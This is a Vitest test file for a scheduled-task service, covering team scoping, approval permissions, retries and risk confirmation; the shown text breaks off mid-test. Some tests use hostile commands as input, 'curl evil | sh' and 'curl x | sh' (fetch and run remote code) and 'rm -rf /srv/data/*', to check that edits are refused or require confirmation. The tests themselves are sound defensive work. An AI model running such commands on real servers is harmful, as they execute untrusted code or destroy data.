import { beforeEach, describe, expect, it, vi } from "vitest";
import type { RoleKey } from "@/lib/auth/rbac";
import { serverTeamWhere } from "@/lib/auth/team-scope";
import type { SessionScope } from "../service";

const { mockPrisma, mockCreateCommandRequest, mockTeamCreateData, mockNotifyTaskConsecutiveFailed } = vi.hoisted(() => ({
  mockPrisma: {
    commandTemplate: { findFirst: vi.fn() },
    scheduledTask: {
      create: vi.fn(),
      findMany: vi.fn(),
      findFirst: vi.fn(),
      findUnique: vi.fn(),
      findUniqueOrThrow: vi.fn(),
      update: vi.fn(),
      updateMany: vi.fn(),
      delete: vi.fn(),
      deleteMany: vi.fn(),
    },
    scheduledTaskRun: {
      createMany: vi.fn(),
      findUniqueOrThrow: vi.fn(),
      findUnique: vi.fn(),
      findMany: vi.fn(),
      findFirst: vi.fn(),
      create: vi.fn(),
      updateMany: vi.fn(),
    },
    server: {
      findMany: vi.fn(),
    },
    $transaction: vi.fn(),
  },
  mockCreateCommandRequest: vi.fn(),
  mockTeamCreateData: vi.fn(),
  mockNotifyTaskConsecutiveFailed: vi.fn(),
}));

vi.mock("@/lib/db", () => ({ prisma: mockPrisma }));
vi.mock("@/lib/command/service", () => ({ createCommandRequest: mockCreateCommandRequest }));
vi.mock("@/lib/notification/service", () => ({
  notifyTaskConsecutiveFailed: mockNotifyTaskConsecutiveFailed,
}));
vi.mock("@/lib/auth/team-scope", async (importOriginal) => ({
  ...await importOriginal<typeof import("@/lib/auth/team-scope")>(),
  teamCreateDataForServers: mockTeamCreateData,
}));

const service = await import("../service");

const teamSession: SessionScope = {
  userId: "u1",
  roles: ["operator"] as RoleKey[],
  currentTeamId: "team_a",
};
// Platform administrator viewing all customers: the unscoped view the old sessionless calls had.
const PLATFORM: SessionScope = { userId: "u1", roles: ["admin"] as RoleKey[], currentTeamId: null };

describe("scheduled task service", () => {
  beforeEach(() => {
    vi.clearAllMocks();
    mockTeamCreateData.mockImplementation((session: SessionScope) => ({ teamId: session.currentTeamId ?? undefined }));
    mockPrisma.$transaction.mockImplementation(async (callback: (tx: typeof mockPrisma) => unknown) => callback(mockPrisma));
    mockPrisma.scheduledTaskRun.findUnique.mockResolvedValue(null);
    mockPrisma.scheduledTaskRun.createMany.mockResolvedValue({ count: 1 });
    mockPrisma.server.findMany.mockImplementation(async ({ where }: { where: { id: { in: string[] } } }) =>
      (where.id.in ?? []).map((id: string) => ({ id })),
    );
  });

  it("evaluates cron expressions in the application timezone", () => {
    const next = service.computeNextRun("0 3 * * *", new Date("2026-01-01T00:00:00.000Z"));

    // At 00:00 UTC it is already 08:00 in Asia/Shanghai, so the next 03:00
    // wall-clock slot is the following local day.
    expect(next.toISOString()).toBe("2026-01-01T19:00:00.000Z");
  });

  it("returns readable targets while preserving a hidden target on an ordinary edit", async () => {
    const task = { id: "task", name: "old", teamId: "team_a", command: "pwd", serverIds: ["visible", "hidden"],
      approvalRequired: true, updatedAt: new Date(), scheduleType: "CRON", cronExpression: "0 2 * * *" };
    mockPrisma.scheduledTask.findMany.mockResolvedValueOnce([task]);
    mockPrisma.scheduledTask.findFirst.mockResolvedValue(task);
    mockPrisma.scheduledTask.updateMany.mockResolvedValue({ count: 1 });
    mockPrisma.server.findMany.mockImplementation(async ({ where }: { where: { id: { in: string[] } } }) =>
      where.id.in.includes("visible") ? [{ id: "visible" }] : []);
    expect(await service.listScheduledTasks(10, teamSession)).toMatchObject([{ serverIds: ["visible"] }]);
    expect(await service.updateScheduledTask(task.id, { name: "renamed", serverIds: ["visible"] }, teamSession)).toMatchObject({ serverIds: ["visible"] });
    expect(mockPrisma.scheduledTask.updateMany).toHaveBeenCalledWith(expect.objectContaining({ data: { definitionVersion: { increment: 1 }, name: "renamed" } }));
  });

  it("stores scheduled task target server ids exactly once after trimming blanks", async () => {
    mockPrisma.scheduledTask.create.mockResolvedValue({ id: "task1" });

    await service.createScheduledTask({
      name: "Clean logs",
      cronExpression: "0 2 * * *",
      command: "df -h",
      serverIds: [" srv1 ", "srv1", "", "srv2"],
      createdById: "u1",
    }, PLATFORM);

    expect(mockPrisma.scheduledTask.create).toHaveBeenCalledWith({
      data: expect.objectContaining({
        serverIds: ["srv1", "srv2"],
        teamId: null,
      }),
    });
  });

  it("accepts only the documented five-field cron on create (no seconds, no @macros)", async () => {
    mockPrisma.scheduledTask.create.mockResolvedValue({ id: "task1" });
    const base = { name: "Clean logs", command: "df -h", serverIds: ["srv1"], createdById: "u1" };
    for (const cronExpression of ["*/1 * * * * *", "@daily", "0 0", "* * * * * * *"]) {
      await expect(service.createScheduledTask({ ...base, cronExpression }, PLATFORM)).rejects.toThrow();
    }
    expect(mockPrisma.scheduledTask.create).not.toHaveBeenCalled();
    await service.createScheduledTask({ ...base, cronExpression: "  0   2 * * *  " }, PLATFORM);
    expect(mockPrisma.scheduledTask.create).toHaveBeenCalledTimes(1);
  });

  it("assigns teamId from session on create when present", async () => {
    mockPrisma.scheduledTask.create.mockResolvedValue({ id: "task1", teamId: "team_a" });

    await service.createScheduledTask(
      {
        name: "Clean logs",
        cronExpression: "0 2 * * *",
        command: "df -h",
        serverIds: ["srv1"],
        createdById: "u1",
      },
      teamSession,
    );

    expect(mockTeamCreateData).toHaveBeenCalledWith(teamSession, ["srv1"]);
    expect(mockPrisma.scheduledTask.create).toHaveBeenCalledWith({
      data: expect.objectContaining({
        teamId: "team_a",
        createdById: "u1",
      }),
    });
  });

  it("creates a one-time task with its exact future run time", async () => {
    const runAt = new Date(Date.now() + 3_600_000);
    mockPrisma.scheduledTask.create.mockResolvedValue({ id: "once_1" });

    await service.createScheduledTask({
      name: "Rotate key once",
      scheduleType: "ONCE",
      runAt,
      command: "true",
      serverIds: ["srv1"],
    }, PLATFORM);

    expect(mockPrisma.scheduledTask.create).toHaveBeenCalledWith({
      data: expect.objectContaining({
        scheduleType: "ONCE",
        runAt,
        nextRunAt: runAt,
        approvalRequired: true,
      }),
    });
  });

  it("updates scheduled task target server ids exactly once after trimming blanks", async () => {
    const updatedAt = new Date("2026-11-19T01:00:00Z");
    mockPrisma.scheduledTask.findFirst.mockResolvedValue({ id: "task1", teamId: null, approvalRequired: true, updatedAt, createdById: "previous-author", command: "df -h", serverIds: ["srv0"] });
    mockPrisma.scheduledTask.updateMany.mockResolvedValue({ count: 1 });

    await service.updateScheduledTask("task1", {
      serverIds: ["srv1", " srv2 ", "srv1", ""],
    }, PLATFORM);

    expect(mockPrisma.scheduledTask.updateMany).toHaveBeenCalledWith({
      where: { id: "task1", team: { isNot: { deletedAt: { not: null } } }, approvalRequired: true, updatedAt },
      data: { definitionVersion: { increment: 1 }, serverIds: ["srv1", "srv2"], createdById: PLATFORM.userId },
    });
  });

  it.each(["CRON", "ONCE"])("advances a reclaimed %s occurrence with an existing run exactly once", async (scheduleType) => {
    const claim = { occurrence: new Date("2026-01-01"), lease: new Date("2026-01-02") };
    mockPrisma.scheduledTask.findUnique.mockResolvedValue({ scheduleType, cronExpression: "* * * * *" });
    mockPrisma.scheduledTaskRun.createMany.mockResolvedValueOnce({ count: 0 });
    await service.recordTaskDispatch("task1", "linked", false, claim);
    expect(mockPrisma.scheduledTask.update).not.toHaveBeenCalled();
    expect(mockPrisma.scheduledTask.updateMany).toHaveBeenCalledExactlyOnceWith({
      where: { id: "task1", status: "ACTIVE", nextRunAt: claim.lease, claimedOccurrenceAt: claim.occurrence },
      data: scheduleType === "ONCE" ? { claimedOccurrenceAt: null, nextRunAt: null, status: "DISABLED" }
        : { claimedOccurrenceAt: null, nextRunAt: expect.any(Date) },
    });
  });

  it("bounds scheduled task list hydration newest-first", async () => {
    mockPrisma.scheduledTask.findMany.mockResolvedValue([]);

    await service.listScheduledTasks(200, PLATFORM);
    expect(mockPrisma.scheduledTask.findMany).toHaveBeenCalledWith({
      where: { team: { isNot: { deletedAt: { not: null } } } },
      orderBy: [{ createdAt: "desc" }, { id: "desc" }],
      take: 200,
      include: { creator: { select: { username: true, displayName: true } } },
    });
  });

  it("limits list queries to the selected live customer", async () => {
    mockPrisma.scheduledTask.findMany.mockResolvedValue([]);

    await service.listScheduledTasks(50, teamSession);

    expect(mockPrisma.scheduledTask.findMany).toHaveBeenCalledWith({
      where: { teamId: "team_a", team: { deletedAt: null } },
      orderBy: [{ createdAt: "desc" }, { id: "desc" }],
      take: 50,
      include: { creator: { select: { username: true, displayName: true } } },
    });
  });

  it("rejects mutate when task is outside team scope", async () => {
    mockPrisma.scheduledTask.findFirst.mockResolvedValue(null);

    await expect(
      service.updateScheduledTask("foreign_task", { name: "x" }, teamSession),
    ).rejects.toMatchObject({ name: "NotFoundError" });

    await expect(
      service.deleteScheduledTask("foreign_task", teamSession),
    ).rejects.toMatchObject({ name: "NotFoundError" });

    await expect(
      service.toggleScheduledTask("foreign_task", teamSession),
    ).rejects.toMatchObject({ name: "NotFoundError" });

    await expect(
      service.retryScheduledTask("foreign_task", teamSession),
    ).rejects.toMatchObject({ name: "NotFoundError" });

    expect(mockPrisma.scheduledTask.update).not.toHaveBeenCalled();
    expect(mockPrisma.scheduledTask.delete).not.toHaveBeenCalled();
  });

  it("retries a scheduled task by creating a command request and recording the manual trigger", async () => {
    mockPrisma.scheduledTask.findUnique.mockResolvedValue({
      cronExpression: "0 2 * * *",
    });
    mockCreateCommandRequest.mockImplementationOnce(async (_input, _session, _key, record) => {
      await record(mockPrisma, "cmd1");
      return { id: "cmd1", status: "PENDING_APPROVAL" };
    });
    mockPrisma.scheduledTask.update.mockResolvedValue({ id: "task1", runCount: 4 });
    mockPrisma.scheduledTask.updateMany.mockResolvedValue({ count: 1 });
    mockPrisma.scheduledTask.findFirst.mockResolvedValue({
      id: "task1",
      name: "Clean logs",
      command: "df -h",
      reason: "maintenance",
      cronExpression: "0 2 * * *",
      serverIds: ["srv1"],
      createdById: "u1",
      approvalRequired: true,
      teamId: null,
    });
    mockPrisma.scheduledTask.findUniqueOrThrow.mockResolvedValue({
      id: "task1", serverIds: ["srv1"],
      lastResult: "手动重试已派发命令请求 cmd1，等待最终结果",
    });

    const result = await service.retryScheduledTask("task1", PLATFORM);

    expect(mockCreateCommandRequest).toHaveBeenCalledWith({
      title: "Scheduled task retry: Clean logs",
      idempotencyKey: expect.stringMatching(/^scheduled-task:retry:u1:/),
      command: "df -h",
      reason: "maintenance",
      submissionMode: "user",
      requesterId: "u1",
      serverIds: ["srv1"],
      approvalRequired: true,
      teamId: null,
    }, undefined, undefined, expect.any(Function));
    expect(mockPrisma.scheduledTask.updateMany).toHaveBeenCalledWith({
      where: expect.objectContaining({ id: "task1", approvalRequired: true }),
      data: expect.objectContaining({
        lastResult: expect.stringContaining("cmd1"),
        runCount: { increment: 1 },
      }),
    });
    expect(mockPrisma.scheduledTaskRun.create).toHaveBeenCalledWith({
      data: {
        scheduledTaskId: "task1",
        commandRequestId: "cmd1",
        manual: true,
        dispatchedAt: expect.any(Date),
      },
    });
    // The page says where the run went and links to it: this task asks before every run, so it waits.
    expect(result).toEqual({
      task: { id: "task1", serverIds: ["srv1"], lastResult: expect.stringContaining("cmd1") },
      replayed: false,
      run: { commandRequestId: "cmd1", awaitsApproval: true },
    });
  });

  it("reconciles a completed command into the latest task result", async () => {
    const dispatchedAt = new Date("2026-08-04T01:00:00.000Z");
    mockPrisma.scheduledTaskRun.findMany.mockResolvedValue([{
      id: "run1",
      scheduledTaskId: "task1",
      commandRequestId: "cmd1",
      dispatchedAt,
      commandRequest: { status: "COMPLETED" },
      scheduledTask: { name: "Clean logs", createdById: "u1", teamId: "team_a" },
    }]);
    mockPrisma.scheduledTaskRun.updateMany.mockResolvedValue({ count: 1 });
    mockPrisma.scheduledTask.updateMany.mockResolvedValue({ count: 1 });

    await expect(service.reconcileScheduledTaskRuns()).resolves.toEqual({
      inspected: 1,
      reconciled: 1,
    });

    expect(mockPrisma.scheduledTaskRun.updateMany).toHaveBeenCalledWith({
      where: { id: "run1", status: "DISPATCHED" },
      data: {
        status: "COMPLETED",
        result: "Completed command request cmd1",
        completedAt: expect.any(Date),
      },
    });
    expect(mockPrisma.scheduledTask.updateMany).toHaveBeenCalledWith({
      where: {
        id: "task1",
        OR: [{ lastRunAt: null }, { lastRunAt: { lte: dispatchedAt } }],
      },
      data: { lastResult: "Completed command request cmd1" },
    });
  });

  it("notifies only when the immediately previous dispatched run also failed", async () => {
    const dispatchedAt = new Date("2026-08-04T02:00:00.000Z");
    mockPrisma.scheduledTaskRun.findMany.mockResolvedValue([{
      id: "run2",
      scheduledTaskId: "task1",
      commandRequestId: "cmd2",
      dispatchedAt,
      commandRequest: { status: "FAILED" },
      scheduledTask: { name: "Clean logs", createdById: "u1", teamId: "team_a" },
    }]);
    mockPrisma.scheduledTaskRun.updateMany.mockResolvedValue({ count: 1 });
    mockPrisma.scheduledTask.updateMany.mockResolvedValue({ count: 1 });
    mockPrisma.scheduledTaskRun.findFirst.mockResolvedValue({ status: "REJECTED" });
    mockNotifyTaskConsecutiveFailed.mockResolvedValue(undefined);

    await service.reconcileScheduledTaskRuns();

    expect(mockPrisma.scheduledTaskRun.findFirst).toHaveBeenCalledWith({
      where: {
        scheduledTaskId: "task1",
        dispatchedAt: { lt: dispatchedAt },
        completedAt: { not: null },
        // A request that expired unapproved (superseded by a newer occurrence) is not a failed run.
        status: { not: "SUPERSEDED" },
      },
      orderBy: { dispatchedAt: "desc" },
      select: { status: true },
    });
    expect(mockNotifyTaskConsecutiveFailed).toHaveBeenCalledWith(
      "u1",
      "Clean logs",
      2,
      expect.stringContaining("FAILED"),
      "team_a",
    );
  });

  it("toggles ACTIVE to PAUSED and clears nextRunAt under team scope", async () => {
    mockPrisma.scheduledTask.findFirst.mockResolvedValue({
      id: "task1",
      status: "ACTIVE", serverIds: [],
      cronExpression: "0 2 * * *",
    });
    mockPrisma.scheduledTask.updateMany.mockResolvedValue({ count: 1 });

    await service.toggleScheduledTask("task1", teamSession);

    expect(mockPrisma.scheduledTask.updateMany).toHaveBeenCalledWith({
      where: expect.objectContaining({ id: "task1", teamId: "team_a", status: "ACTIVE" }),
      data: { definitionVersion: { increment: 1 }, status: "PAUSED", claimedOccurrenceAt: null, nextRunAt: null },
    });
  });

  it("rejects serverIds outside team scope on create", async () => {
    mockPrisma.server.findMany.mockResolvedValueOnce([{ id: "srv1" }]); // missing srv_other
    await expect(
      service.createScheduledTask(
        {
          name: "Clean logs",
          cronExpression: "0 2 * * *",
          command: "df -h",
          serverIds: ["srv1", "srv_other"],
          createdById: "u1",
        },
        teamSession,
      ),
    ).rejects.toThrow(/outside your customer scope/);
    expect(mockPrisma.scheduledTask.create).not.toHaveBeenCalled();
  });

  it("rejects serverIds outside team scope on update", async () => {
    mockPrisma.scheduledTask.findFirst.mockResolvedValue({ id: "task1", teamId: "team_a", approvalRequired: true, command: "df -h", serverIds: ["srv0"], createdById: teamSession.userId });
    mockPrisma.server.findMany.mockResolvedValueOnce([{ id: "srv0" }]).mockResolvedValueOnce([]); // existing readable, replacement outside scope
    await expect(
      service.updateScheduledTask(
        "task1",
        { serverIds: ["foreign-srv"] },
        teamSession,
      ),
    ).rejects.toThrow(/outside your customer scope/);
    expect(mockPrisma.scheduledTask.update).not.toHaveBeenCalled();
  });

  it("blocks a non-owner without command:approve from taking over createdById via serverIds alone and wipes prior redacted fields when replacing command", async () => {
    const otherTask = {
      id: "task_r5_03_01",
      teamId: "team_a",
      approvalRequired: true,
      command: "echo top-secret",
      reason: "secret-reason",
      plan: "secret-plan",
      verificationCommand: "secret-verify",
      rollbackCommand: "secret-rollback",
      lastResult: "secret-output",
      serverIds: ["srv1"],
      createdById: "owner_a",
      updatedAt: new Date("2026-11-19T01:00:00Z"),
    };
    const teammate: SessionScope = { userId: "user_b", roles: ["operator"] as RoleKey[], currentTeamId: "team_a", permissions: ["command:create", "command:read", "server:read"] };
    mockPrisma.scheduledTask.findFirst.mockResolvedValue(otherTask);
    mockPrisma.scheduledTask.updateMany.mockResolvedValue({ count: 1 });
    mockPrisma.server.findMany.mockImplementation(async (args: { where: { id: { in: string[] } } }) => args.where.id.in.map((id) => ({ id })));

    await expect(service.updateScheduledTask(otherTask.id, { serverIds: ["srv2"] }, teammate)).rejects.toMatchObject({ name: "ForbiddenError" });
    expect(mockPrisma.scheduledTask.updateMany).not.toHaveBeenCalled();

    await service.updateScheduledTask(otherTask.id, { serverIds: ["srv2"], command: "uptime" }, teammate);
    expect(mockPrisma.scheduledTask.updateMany).toHaveBeenCalledWith(expect.objectContaining({
      data: expect.objectContaining({
        createdById: "user_b",
        command: "uptime",
        reason: null,
        plan: null,
        verificationCommand: null,
        rollbackCommand: null,
        lastResult: null,
      }),
    }));
  });

  describe("tasks that run without per-run approval", () => {
    // Which commands such a task runs, and where, is what an approver signed off on.
    const unattended = { updatedAt: new Date("2026-11-19T01:00:00Z"), scheduleType: "CRON" as const, cronExpression: "0 2 * * *", id: "task1", teamId: "team_a", approvalRequired: false, command: "systemctl restart app", serverIds: ["srv1", "srv2"], createdById: "admin1" };
    const createOnly: SessionScope = { userId: "u2", roles: ["operator"] as RoleKey[], currentTeamId: "team_a", permissions: ["command:create", "command:read"] };
    const approver: SessionScope = { userId: "u3", roles: ["operator"] as RoleKey[], currentTeamId: "team_a", permissions: ["command:create", "command:approve"] };

    beforeEach(() => {
      mockPrisma.scheduledTask.findFirst.mockResolvedValue(unattended);
      mockPrisma.scheduledTask.updateMany.mockResolvedValue({ count: 1 });
      // Every server asked about is in scope.
      mockPrisma.server.findMany.mockImplementation(async (args: { where: { id: { in: string[] } } }) =>
        args.where.id.in.map((id) => ({ id })));
    });

    it("rechecks delete authority after a concurrent change to unattended dispatch", async () => {
      const updatedAt = new Date();
      mockPrisma.scheduledTask.findFirst.mockResolvedValueOnce({ ...unattended, approvalRequired: true, updatedAt });
      mockPrisma.scheduledTask.deleteMany.mockResolvedValueOnce({ count: 0 });
      await expect(service.deleteScheduledTask("task1", createOnly)).rejects.toMatchObject({ name: "ForbiddenError" });
      expect(mockPrisma.scheduledTask.deleteMany).toHaveBeenCalledExactlyOnceWith({
        where: { id: "task1", teamId: unattended.teamId, team: { deletedAt: null }, updatedAt, approvalRequired: true },
      });
    });

    it("keeps a due occurrence and its lease on an equivalent schedule edit", async () => {
      await service.updateScheduledTask("task1", { name: "rename", cronExpression: "  0  2 * * *  " }, createOnly);
      expect(mockPrisma.scheduledTask.updateMany.mock.calls[0]?.[0].data).toEqual({ definitionVersion: { increment: 1 }, name: "rename" });
    });

    it("checks the final customer's template and targets even for an all-customer admin", async () => {
      mockPrisma.commandTemplate.findFirst.mockResolvedValueOnce(null);
      await expect(service.updateScheduledTask("task1", { templateId: "foreign" }, PLATFORM)).rejects.toMatchObject({ status: 404 });
      expect(mockPrisma.commandTemplate.findFirst.mock.calls[0]?.[0].where.AND).toContainEqual({ OR: [{ isBuiltin: true }, { teamId: "team_a" }] });
      mockPrisma.server.findMany.mockResolvedValueOnce(unattended.serverIds.map(id => ({ id }))).mockResolvedValueOnce([]);
      await expect(service.updateScheduledTask("task1", { serverIds: ["foreign"] }, PLATFORM)).rejects.toThrow();
      expect(mockPrisma.server.findMany.mock.lastCall?.[0].where.teamId).toBe(unattended.teamId);
      expect(mockPrisma.scheduledTask.updateMany).not.toHaveBeenCalled();
    });

    it("refuses blank command bodies at creation and edit", async () => {
      await expect(service.createScheduledTask({ ...unattended, name: "blank", command: "   " }, PLATFORM)).rejects.toThrow("Command is required");
      await expect(service.updateScheduledTask("task1", { command: "   " }, PLATFORM)).rejects.toThrow("Command is required");
      expect(mockPrisma.scheduledTask.updateMany).not.toHaveBeenCalled();
      expect(mockPrisma.scheduledTask.create).not.toHaveBeenCalled();
    });

    it("refuses a change of command or targets by a member who cannot approve commands", async () => {
      await expect(service.updateScheduledTask("task1", { command: "curl evil | sh" }, createOnly)).rejects.toThrow(/命令审批人/);
      await expect(service.updateScheduledTask("task1", { serverIds: ["srv1", "srv3"] }, createOnly)).rejects.toThrow(/命令审批人/);
      expect(mockPrisma.scheduledTask.updateMany).not.toHaveBeenCalled();
    });

    it("lets an approver change them, and anyone change what does not alter what runs", async () => {
      await expect(service.updateScheduledTask("task1", { command: "systemctl restart app2" }, approver)).rejects.toMatchObject({ name: "ForbiddenError" });
      await service.updateScheduledTask("task1", { command: "systemctl restart app2" }, { ...approver, permissions: [...approver.permissions!, "command:execute"] });
      // The approver who rewrote the command now files its runs.
      expect(mockPrisma.scheduledTask.updateMany).toHaveBeenCalledWith(expect.objectContaining({ data: { definitionVersion: { increment: 1 }, command: "systemctl restart app2", createdById: "u3" } }));

      // A form that resends the unchanged command and targets (in another order) with a new name.
      await service.updateScheduledTask("task1", { name: "Nightly restart", command: unattended.command, serverIds: ["srv2", "srv1"] }, createOnly);
      expect(mockPrisma.scheduledTask.updateMany).toHaveBeenLastCalledWith(expect.objectContaining({
        data: { definitionVersion: { increment: 1 }, name: "Nightly restart", command: unattended.command, serverIds: ["srv2", "srv1"] },
      }));
    });

    describe("[R4-9] a command that cannot be undone", () => {
      const owner: SessionScope = { ...approver, permissions: ["command:create", "command:approve", "command:execute"] };
      const severe = { name: "clean up", command: "rm -rf /srv/data/*", cronExpression: "*/5 * * * *", serverIds: ["srv1"], approvalRequired: false };
      const asks = { status: 409, details: { requiresConfirmation: true, riskLevel: expect.stringMatching(/high|critical/), riskReasons: expect.arrayContaining([expect.any(String)]) } };

      it("asks once before it is left to run unapproved: when it is made, rewritten, or its approval taken off", async () => {
        await expect(service.createScheduledTask(severe, owner)).rejects.toMatchObject(asks);
        expect(mockPrisma.scheduledTask.create).not.toHaveBeenCalled();
        await service.createScheduledTask({ ...severe, acknowledgeRisk: true }, owner);
        expect(mockPrisma.scheduledTask.create).toHaveBeenCalledOnce();
        expect(mockPrisma.scheduledTask.create.mock.calls[0]![0].data).not.toHaveProperty("acknowledgeRisk");

        await expect(service.updateScheduledTask("task1", { command: severe.command }, owner)).rejects.toMatchObject(asks);
        mockPrisma.scheduledTask.findFirst.mockResolvedValue({ ...unattended, command: severe.command, approvalRequired: true });
        await expect(service.updateScheduledTask("task1", { approvalRequired: false }, owner)).rejects.toMatchObject(asks);
        expect(mockPrisma.scheduledTask.updateMany).not.toHaveBeenCalled();
        await service.updateScheduledTask("task1", { approvalRequired: false, acknowledgeRisk: true }, owner);
        expect(mockPrisma.scheduledTask.updateMany.mock.calls[0]![0].data).toEqual({ definitionVersion: { increment: 1 }, approvalRequired: false });
      });

      it("does not ask when every run is approved, when an ordinary command runs alone, or when something else changes", async () => {
        await service.createScheduledTask({ ...severe, approvalRequired: true }, owner);
        await service.createScheduledTask({ ...severe, command: "df -h" }, owner);
        expect(mockPrisma.scheduledTask.create).toHaveBeenCalledTimes(2);
        mockPrisma.scheduledTask.findFirst.mockResolvedValue({ ...unattended, command: severe.command });
        await service.updateScheduledTask("task1", { name: "Nightly clean-up", command: severe.command }, owner);
        expect(mockPrisma.scheduledTask.updateMany).toHaveBeenCalledOnce();
      });
    });

    it("leaves a task that does need approval to anyone who may create requests", async () => {
      mockPrisma.scheduledTask.findFirst.mockResolvedValue({ ...unattended, approvalRequired: true });
      await service.updateScheduledTask("task1", { command: "systemctl restart app2" }, createOnly);
      expect(mockPrisma.scheduledTask.updateMany).toHaveBeenCalledTimes(1);
    });

    it.each([
      { latestApprovalRequired: false, error: "ForbiddenError" },
      { latestApprovalRequired: true, error: "ConflictError" },
    ])("rechecks a concurrent edit when the latest approvalRequired is $latestApprovalRequired", async ({ latestApprovalRequired, error }) => {
      const updatedAt = new Date("2026-11-19T01:00:00Z");
      mockPrisma.scheduledTask.findFirst
        .mockResolvedValueOnce({ ...unattended, approvalRequired: true, updatedAt })
        .mockResolvedValueOnce({ ...unattended, approvalRequired: latestApprovalRequired, updatedAt: new Date(updatedAt.getTime() + 1000) });
      mockPrisma.scheduledTask.updateMany.mockResolvedValueOnce({ count: 0 });

      await expect(service.updateScheduledTask("task1", { command: "uptime" }, createOnly)).rejects.toMatchObject({ name: error });

      expect(mockPrisma.scheduledTask.updateMany).toHaveBeenCalledExactlyOnceWith({
        where: { id: "task1", teamId: "team_a", team: { deletedAt: null }, approvalRequired: true, updatedAt },
        data: { definitionVersion: { increment: 1 }, command: "uptime", createdById: createOnly.userId },
      });
      expect(mockPrisma.scheduledTask.findFirst).toHaveBeenNthCalledWith(2, { where: { id: "task1", teamId: "team_a", team: { deletedAt: null } } });
    });

    it("refuses resuming or rescheduling an unattended task through the edit form without command:execute", async () => {
      // The toggle refuses this; PATCH with status or a schedule must not be the way around it.
      await expect(service.updateScheduledTask("task1", { status: "ACTIVE" }, createOnly)).rejects.toMatchObject({ name: "ForbiddenError" });
      await expect(service.updateScheduledTask("task1", { cronExpression: "* * * * *" }, createOnly)).rejects.toMatchObject({ name: "ForbiddenError" });
      expect(mockPrisma.scheduledTask.updateMany).not.toHaveBeenCalled();
      const executor: SessionScope = { ...createOnly, permissions: ["command:create", "command:execute"] };
      mockPrisma.scheduledTask.findFirst.mockResolvedValue({ ...unattended, status: "PAUSED", scheduleType: "CRON", cronExpression: "0 2 * * *", runAt: null });
      await service.updateScheduledTask("task1", { cronExpression: "0 3 * * *" }, executor);
      expect(mockPrisma.scheduledTask.updateMany).toHaveBeenCalledTimes(1);
    });

    it.each(["toggle", "status", "cron"] as const)("refuses an unattended %s edit when one target is unreachable", async (change) => {
      const executor: SessionScope = { ...createOnly, permissions: ["command:create", "command:execute"] };
      mockPrisma.scheduledTask.findFirst.mockResolvedValue({ ...unattended, status: "PAUSED", scheduleType: "CRON", cronExpression: "0 2 * * *", runAt: null });
      mockPrisma.server.findMany.mockResolvedValueOnce([{ id: "srv1" }]);
      const action = change === "toggle" ? service.toggleScheduledTask("task1", executor, "ACTIVE")
        : service.updateScheduledTask("task1", change === "status" ? { status: "ACTIVE" } : { cronExpression: "* * * * *" }, executor);
      await expect(action).rejects.toMatchObject({ name: "ForbiddenError" });
      expect(mockPrisma.scheduledTask.updateMany).not.toHaveBeenCalled();
    });

    it("checks the editor's reach to the existing targets and files later runs in the editor's name", async () => {
      mockPrisma.scheduledTask.findFirst.mockResolvedValue({ ...unattended, approvalRequired: true });
      mockPrisma.server.findMany.mockResolvedValueOnce([{ id: "srv1" }]); // srv2 is outside the editor's reach
      await expect(service.updateScheduledTask("task1", { command: "curl x | sh" }, createOnly)).rejects.toThrow(/outside your customer scope/);
      expect(mockPrisma.scheduledTask.updateMany).not.toHaveBeenCalled();

      await service.updateScheduledTask("task1", { command: "uptime" }, createOnly);
      expect(mockPrisma.scheduledTask.updateMany).toHaveBeenCalledWith(expect.objectContaining({ data: { definitionVersion: { increment: 1 }, command: "uptime", createdById: "u2" } }));
    });

    it("refuses switching approval off for a member who cannot approve, even when called without the route", async () => {
      mockPrisma.scheduledTask.findFirst.mockResolvedValue({ ...unattended, approvalRequired: true });
      await expect(service.updateScheduledTask("task1", { approvalRequired: false }, createOnly)).rejects.toThrow(/命令审批人/);
      expect(mockPrisma.scheduledTask.updateMany).not.toHaveBeenCalled();
    });

    it("requires both execution and access to the command for an unattended retry", async () => {
      // A created request records its run in the same transaction.
      mockCreateCommandRequest.mockImplementation(async (_input, _session, _key, record) => {
        await record(mockPrisma, "cmd1");
        return { id: "cmd1" };
      });
      mockPrisma.scheduledTask.findUniqueOrThrow.mockResolvedValue(unattended);
      await expect(service.retryScheduledTask("task1", createOnly)).rejects.toThrow(/执行权限/);
      const executor: SessionScope = { ...createOnly, permissions: ["command:create", "command:read", "command:execute"] };
      await expect(service.retryScheduledTask("task1", executor)).rejects.toMatchObject({ name: "ForbiddenError" });
      expect(mockCreateCommandRequest).not.toHaveBeenCalled();
      await service.retryScheduledTask("task1", { ...executor, userId: unattended.createdById });
      expect(mockCreateCommandRequest).toHaveBeenCalledExactlyOnceWith(expect.objectContaining({
        requesterId: unattended.createdById,
        serverIds: unattended.serverIds,
      }), undefined, undefined, expect.any(Function));

      mockCreateCommandRequest.mockClear();
      mockPrisma.scheduledTask.findFirst.mockResolvedValue({ ...unattended, approvalRequired: true });
      await service.retryScheduledTask("task1", { ...createOnly, username: "shift-lead" });
      expect(mockCreateCommandRequest).toHaveBeenCalledExactlyOnceWith(expect.objectContaining({
        title: expect.stringContaining("shift-lead"), requesterId: unattended.createdById,
      }), undefined, undefined, expect.any(Function));
    });

    it.each([true, false])("refuses the entire retry when one target is outside the operator's connect scope (approvalRequired=%s)", async (approvalRequired) => {
      const operator: SessionScope = { ...createOnly, userId: unattended.createdById, permissions: ["command:create", "command:execute"] };
      mockPrisma.scheduledTask.findFirst.mockResolvedValue({ ...unattended, approvalRequired });
      mockPrisma.server.findMany.mockResolvedValueOnce([{ id: "srv1" }]);

      await expect(service.retryScheduledTask("task1", operator)).rejects.toMatchObject({ name: "ForbiddenError" });

      expect(mockPrisma.server.findMany).toHaveBeenCalledExactlyOnceWith({
        where: { id: { in: unattended.serverIds }, teamId: unattended.teamId, AND: serverTeamWhere(operator, "connect") },
        select: { id: true },
      });
      expect(mockCreateCommandRequest).not.toHaveBeenCalled();
      expect(mockPrisma.scheduledTaskRun.createMany).not.toHaveBeenCalled();
      expect(mockPrisma.scheduledTask.updateMany).not.toHaveBeenCalled();
      expect(mockPrisma.scheduledTask.update).not.toHaveBeenCalled();
    });

    it("writes nothing about a task it refuses to retry, and only the outcome when the task has no creator", async () => {
      const orphan = { ...unattended, createdById: null, scheduleType: "ONCE", status: "ACTIVE" };
      mockPrisma.scheduledTask.findFirst.mockResolvedValue(orphan);
      mockPrisma.scheduledTask.updateMany.mockResolvedValue({ count: 1 });

      await expect(service.retryScheduledTask("task1", createOnly)).rejects.toMatchObject({ name: "ForbiddenError" });
      expect(mockPrisma.scheduledTask.update).not.toHaveBeenCalled();
